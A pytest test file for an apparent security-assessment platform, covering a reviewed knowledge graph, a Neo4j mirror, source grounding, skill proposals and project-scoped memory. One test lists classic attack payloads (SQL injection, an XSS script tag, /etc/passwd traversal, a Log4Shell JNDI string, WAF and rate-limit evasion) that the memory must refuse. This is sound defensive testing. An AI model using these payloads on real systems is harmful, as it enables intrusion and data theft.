"""Phase 5: knowledge graph (seed, candidates, review, Neo4j mirror), source grounding of
feature security objectives, skill-registry proposals and reviewed cross-run memory."""

from __future__ import annotations

from pathlib import Path
from typing import Any

import pytest

from secassess.contracts.common import Principal, PrincipalKind, Role
from secassess.contracts.knowledge import (
    KgEdgeKind,
    KgNodeKind,
    MemoryKind,
    MemoryStatus,
    MemoryVisibility,
    ReviewState,
)
from secassess.contracts.recon import ObservationOrigin, ReconModule
from secassess.coverage.catalog_loader import baseline_catalog
from secassess.knowledge.graph import Neo4jMirror, kg_id
from secassess.knowledge.hub import KnowledgePermissionError
from secassess.knowledge.memory import MemoryPermissionError, MemoryRuleError
from secassess.policy.service import PolicyConfig
from secassess.recon.parsers import ImportFormat
from secassess.registries.service import RegistryAccessError

from .conftest import APPROVER, make_engagement
from .phase5_support import Rig, build_rig, seed_corpus


@pytest.fixture
def rig(tmp_path: Path) -> Rig:
    return build_rig(tmp_path, config=PolicyConfig(workers_enabled=True))


def _approve_candidates(rig: Rig, key_fragment: str) -> list[Any]:
    graph = rig.plat.knowledge_graph
    out = []
    nodes = graph.nodes_by_id({e.target for e in graph.candidates(rig.reader(rig.reviewer))})
    for e in graph.candidates(rig.reader(rig.reviewer)):
        if key_fragment in nodes[e.target].key:
            out.append(graph.review_edge(actor=rig.reviewer, reader=rig.reader(rig.reviewer),
                                         edge_id=e.id, approve=True))
    return out


# ------------------------------------------------------------------ knowledge graph
def test_graph_seeded_from_reviewed_catalog_and_separate(rig: Rig) -> None:
    graph = rig.plat.knowledge_graph
    approved = graph.edges(status=ReviewState.APPROVED)
    assert approved and all(e.provenance.startswith("seed:catalog@") for e in approved)
    tc = kg_id(KgNodeKind.TEST_CASE, "TC-AUTH-002", "global")
    targets = graph.nodes_by_id({e.target for e in approved if e.source == tc})
    keys = {n.key for n in targets.values()}
    assert {"CWE-307", "A07:2021", "API2:2023", "analyst_manual",
            "area:authentication"} <= keys
    # Re-seeding is idempotent; knowledge-graph ids never collide with application graph ids.
    assert graph.seed_from_catalog(baseline_catalog()) == 0
    assert tc.startswith("kg_")


def test_extracted_relationships_need_review(rig: Rig) -> None:
    docs = seed_corpus(rig)
    graph, hub = rig.plat.knowledge_graph, rig.plat.knowledge
    cands = graph.candidates(rig.reader(rig.reviewer))
    assert cands and all(e.status is ReviewState.CANDIDATE and e.evidence_chunk_id
                         for e in cands)
    reader = rig.reader(rig.analyst)
    # Unreviewed candidates never ground anything.
    assert all(r.method == "hybrid" for r in rig.plat.grounding.references(reader, "TC-AUTH-002"))
    with pytest.raises(KnowledgePermissionError):  # analysts cannot approve relationships
        graph.review_edge(actor=rig.analyst, reader=reader, edge_id=cands[0].id, approve=True)
    approved = _approve_candidates(rig, "CWE-307")
    assert approved and approved[0].reviewed_by == rig.reviewer.id
    refs = rig.plat.grounding.references(reader, "TC-AUTH-002")
    graph_refs = [r for r in refs if r.method == "graph"]
    assert graph_refs and "CWE-307" in graph_refs[0].via
    assert graph_refs[0].citation.document_id == docs["checklist"]
    assert graph_refs[0].citation.section == "Brute force protection"
    assert hub.validate_citation(reader, graph_refs[0].citation)[0]
    # Rejected candidates disappear from the queue.
    rest = graph.candidates(rig.reader(rig.reviewer))
    graph.review_edge(actor=rig.reviewer, reader=rig.reader(rig.reviewer), edge_id=rest[0].id,
                      approve=False)
    assert rest[0].id not in {e.id for e in graph.candidates(rig.reader(rig.reviewer))}


def test_grounding_respects_revocation_and_permissions(rig: Rig) -> None:
    docs = seed_corpus(rig)
    _approve_candidates(rig, "CWE-307")
    g, hub = rig.plat.grounding, rig.plat.knowledge
    assert g.references(rig.reader(rig.analyst), "TC-AUTH-002")
    hub.revoke_document(actor=rig.admin, reader=rig.reader(rig.admin),
                        document_id=docs["checklist"], reason="outdated")
    refs = g.references(rig.reader(rig.analyst), "TC-AUTH-002")
    assert all(r.citation.document_id != docs["checklist"] for r in refs)
    # Private notes never ground objectives for anyone but their owner.
    assert all(r.citation.document_id != docs["private"]
               for r in g.references(rig.reader(rig.reviewer), "TC-PRV-003"))


def test_feature_objectives_link_to_cited_sources(rig: Rig) -> None:
    seed_corpus(rig)
    _approve_candidates(rig, "CWE-639")
    refs = rig.plat.grounding.references(rig.reader(rig.analyst), "TC-API-001")
    assert refs and refs[0].method == "graph" and refs[0].citation.page_start == 1
    rate = rig.plat.grounding.references(rig.reader(rig.analyst), "TC-API-005")
    assert any(r.citation.page_start == 2 for r in rate)


def test_neo4j_mirror_uses_parameterised_cypher_and_approved_only(rig: Rig) -> None:
    class FakeSession:
        def __init__(self, log: list[tuple[str, dict[str, Any]]]) -> None:
            self.log = log

        def __enter__(self) -> FakeSession:
            return self

        def __exit__(self, *a: Any) -> None:
            return None

        def run(self, query: str, **params: Any) -> list[dict[str, Any]]:
            self.log.append((query, params))
            return [{"chunk": "kch_x"}]

    class FakeDriver:
        def __init__(self) -> None:
            self.log: list[tuple[str, dict[str, Any]]] = []

        def session(self, database: str) -> FakeSession:
            assert database == "neo4j"
            return FakeSession(self.log)

    driver = FakeDriver()
    rig.plat.knowledge_graph._mirror = Neo4jMirror(driver)
    seed_corpus(rig)
    approved = _approve_candidates(rig, "CWE-307")
    queries = [q for q, _ in driver.log]
    assert queries and all("$" in q for q in queries)
    assert not any("Ignore" in q or "evil.example" in q for q in queries)  # data only in params
    rel_ids = {p["id"] for q, p in driver.log if q.startswith("MATCH")}
    assert approved[0].id in rel_ids
    pending = {e.id for e in rig.plat.knowledge_graph.candidates(rig.reader(rig.reviewer))}
    assert not (pending & rel_ids)  # candidates never reach Neo4j
    assert Neo4jMirror(driver).objective_chunk_ids("TC-AUTH-002", ["global"]) == ["kch_x"]
    assert KgEdgeKind.DESCRIBES.value == "describes"


# -------------------------------------------------------------------- skill registry
def test_skill_proposals_are_reviewed_drafts_with_references(rig: Rig) -> None:
    docs = seed_corpus(rig)
    skills, reg = rig.plat.skills, rig.plat.registries
    entry = skills.propose_from_document(actor=rig.admin, reader=rig.reader(rig.admin),
                                         document_id=docs["skill"])
    assert entry["status"] == "draft" and entry["metadata"]["grants_authority"] is False
    assert entry["metadata"]["source_references"]
    assert entry["metadata"]["referenced_capabilities"] == []
    with pytest.raises(RegistryAccessError):  # proposer cannot approve their own proposal
        reg.review_version(actor=rig.admin, kind="skill", entry_id=entry["entry_id"],
                           version=entry["version"])
    reviewed = reg.review_version(actor=rig.reviewer, kind="skill", entry_id=entry["entry_id"],
                                  version=entry["version"])
    assert reviewed["status"] == "reviewed"
    grounded = skills.ground_skill(actor=rig.reviewer, reader=rig.reader(rig.reviewer),
                                   entry_id="inventory")
    assert grounded["status"] == "draft" and grounded["version"] == "1.0.1"
    assert "source_references" in grounded["metadata"]
    with pytest.raises(RegistryAccessError):  # analysts cannot create registry versions
        skills.ground_skill(actor=rig.analyst, reader=rig.reader(rig.analyst),
                            entry_id="inventory")


# ---------------------------------------------------------------------------- memory
def _evidence(rig: Rig, eng_id: str) -> str:
    core = rig.plat.core
    if core.engagements.get(eng_id) is None:
        core.engagements.register(make_engagement(id=eng_id, project_id=rig.pa), APPROVER)
    core.capabilities.enable("inventory.import", rig.admin)
    rig.plat.recon.install(rig.admin)
    r = rig.plat.recon.run_import(
        engagement_id=eng_id, requested_by=rig.analyst, origin=ObservationOrigin.INVENTORY_EXPORT,
        source_label="asset-register", fmt=ImportFormat.LINES,
        modules=[ReconModule.DOMAIN_INVENTORY],
        content=f"app.example.com\n# {eng_id}\n".encode())
    assert r.evidence_id, r
    return r.evidence_id


def test_memory_private_reviewed_versioned_revocable(rig: Rig) -> None:
    mem = rig.plat.memory
    ev = _evidence(rig, "eng-run1")
    m = mem.propose(author=rig.analyst, project_id=rig.pa, kind=MemoryKind.OBSERVATION_SUMMARY,
                    title="Login throttling observed", body="Login returned 429 after 5 tries.",
                    source_engagement_id="eng-run1", evidence_ids=[ev], source_run_id="task-1")
    assert m.visibility is MemoryVisibility.PRIVATE and m.status is MemoryStatus.PROPOSED
    assert mem.recall(rig.pa, rig.analyst) == []  # not reviewed yet
    with pytest.raises(LookupError):  # private: invisible to others, even reviewers
        mem.get(rig.pa, m.id, rig.reviewer)
    m = mem.review(project_id=rig.pa, memory_id=m.id, reviewer=rig.analyst, approve=True)
    rec = mem.recall(rig.pa, rig.analyst)
    assert len(rec) == 1 and rec[0].content.trust == "untrusted" and rec[0].evidence_ok
    assert mem.recall(rig.pa, rig.reviewer) == []
    assert mem.recall(rig.pb, rig.analyst) == []  # project-scoped
    # Sharing with the project is a new version needing an independent reviewer.
    v2 = mem.new_version(project_id=rig.pa, memory_id=m.id, author=rig.analyst,
                         body="Login returned 429 after 5 tries; lockout 15 min.",
                         visibility=MemoryVisibility.PROJECT)
    assert v2.version == 2 and v2.lineage_id == m.lineage_id
    with pytest.raises(MemoryPermissionError):
        mem.review(project_id=rig.pa, memory_id=v2.id, reviewer=rig.analyst, approve=True)
    mem.review(project_id=rig.pa, memory_id=v2.id, reviewer=rig.reviewer, approve=True)
    versions = mem.versions(rig.pa, m.lineage_id, rig.analyst)
    assert [x.status for x in versions] == [MemoryStatus.SUPERSEDED, MemoryStatus.APPROVED]
    assert [r.item.id for r in mem.recall(rig.pa, rig.reviewer)] == [v2.id]
    mem.revoke(project_id=rig.pa, memory_id=v2.id, actor=rig.reviewer, reason="stale")
    assert mem.recall(rig.pa, rig.analyst) == []


def test_memory_refuses_payloads_evasion_and_agents(rig: Rig) -> None:
    mem = rig.plat.memory
    ev = _evidence(rig, "eng-run1")
    bad = [
        "Use ' OR 1=1 -- on the login form",
        "Payload <script>alert(1)</script> works in search",
        "Read ../../../../etc/passwd via download",
        "Bypass the WAF by double URL-encoding the parameter",
        "Evade rate limiting by rotating source IPs",
        "Inject ${jndi:ldap://x/a} in the header",
    ]
    for body in bad:
        with pytest.raises(MemoryRuleError, match="refused"):
            mem.propose(author=rig.analyst, project_id=rig.pa, kind=MemoryKind.METHODOLOGY_NOTE,
                        title="note", body=body, source_engagement_id="eng-run1")
    agent = Principal(id="agent.recon", kind=PrincipalKind.AGENT, roles=frozenset({Role.ANALYST}))
    with pytest.raises(MemoryPermissionError):
        mem.propose(author=agent, project_id=rig.pa, kind=MemoryKind.METHODOLOGY_NOTE,
                    title="auto note", body="automatically captured", source_engagement_id="e")
    with pytest.raises(MemoryRuleError, match="must cite evidence"):
        mem.propose(author=rig.analyst, project_id=rig.pa, kind=MemoryKind.HISTORICAL_FINDING,
                    title="IDOR on profile", body="Profile endpoint lacked object checks.",
                    source_engagement_id="eng-run1")
    with pytest.raises(MemoryRuleError, match="not found in the source engagement"):
        mem.propose(author=rig.analyst, project_id=rig.pa, kind=MemoryKind.HISTORICAL_FINDING,
                    title="IDOR on profile", body="Profile endpoint lacked object checks.",
                    source_engagement_id="eng-other", evidence_ids=[ev])
    assert mem.list_items(rig.pa, rig.analyst) == []


def test_historical_findings_need_current_evidence(rig: Rig) -> None:
    mem = rig.plat.memory
    old_ev = _evidence(rig, "eng-run1")
    m = mem.propose(author=rig.analyst, project_id=rig.pa, kind=MemoryKind.HISTORICAL_FINDING,
                    title="Profile IDOR (2026-Q3)", body="Profile endpoint lacked object checks.",
                    source_engagement_id="eng-run1", evidence_ids=[old_ev],
                    visibility=MemoryVisibility.PROJECT)
    mem.review(project_id=rig.pa, memory_id=m.id, reviewer=rig.reviewer, approve=True)
    rec = mem.recall(rig.pa, rig.reviewer)
    assert rec[0].requires_current_evidence is True
    with pytest.raises(MemoryRuleError, match="later engagement"):
        mem.attach_current_evidence(project_id=rig.pa, memory_id=m.id, engagement_id="eng-run1",
                                    evidence_ids=[old_ev], actor=rig.analyst)
    with pytest.raises(MemoryRuleError, match="not found"):  # old evidence is not current
        mem.attach_current_evidence(project_id=rig.pa, memory_id=m.id, engagement_id="eng-run2",
                                    evidence_ids=[old_ev], actor=rig.analyst)
    new_ev = _evidence(rig, "eng-run2")
    r = mem.attach_current_evidence(project_id=rig.pa, memory_id=m.id,
                                    engagement_id="eng-run2", evidence_ids=[new_ev],
                                    actor=rig.analyst)
    assert r.state == "current_evidence_attached"  # still not "confirmed"
    # Tampered source evidence is flagged on recall.
    meta = rig.plat.core.evidence.get(rig.pa, old_ev)
    from secassess.storage.orm import EvidenceBlobRow

    with rig.plat.db.session() as s:
        row = s.get(EvidenceBlobRow, meta.artifact.storage_ref)
        row.data = b"tampered"
    assert mem.recall(rig.pa, rig.reviewer)[0].evidence_ok is False


def test_hybrid_references_are_precise_and_skip_injected_sources(rig: Rig) -> None:
    docs = seed_corpus(rig)
    g, r = rig.plat.grounding, rig.reader(rig.analyst)
    expected = {"TC-AUTH-002": ("checklist", "Brute force protection"),
                "TC-AUTH-004": ("checklist", "Session cookies"),
                "TC-PWR-001": ("checklist", "Password reset"),
                "TC-API-001": ("pdf", None), "TC-API-005": ("pdf", None),
                "TC-PRV-002": ("book", None)}
    for tc, (key, section) in expected.items():
        refs = g.references(r, tc)
        assert [x.citation.document_id for x in refs] == [docs[key]], (tc, refs)
        if section:
            assert refs[0].citation.section == section
    # Objectives with no matching source get no reference rather than a weak one.
    for tc in ("TC-AUTH-001", "TC-AUTH-005", "TC-BIZ-001"):
        assert g.references(r, tc) == [], tc
    assert all(x.citation.document_id != docs["injection"]
               for tc in expected for x in g.references(r, tc))
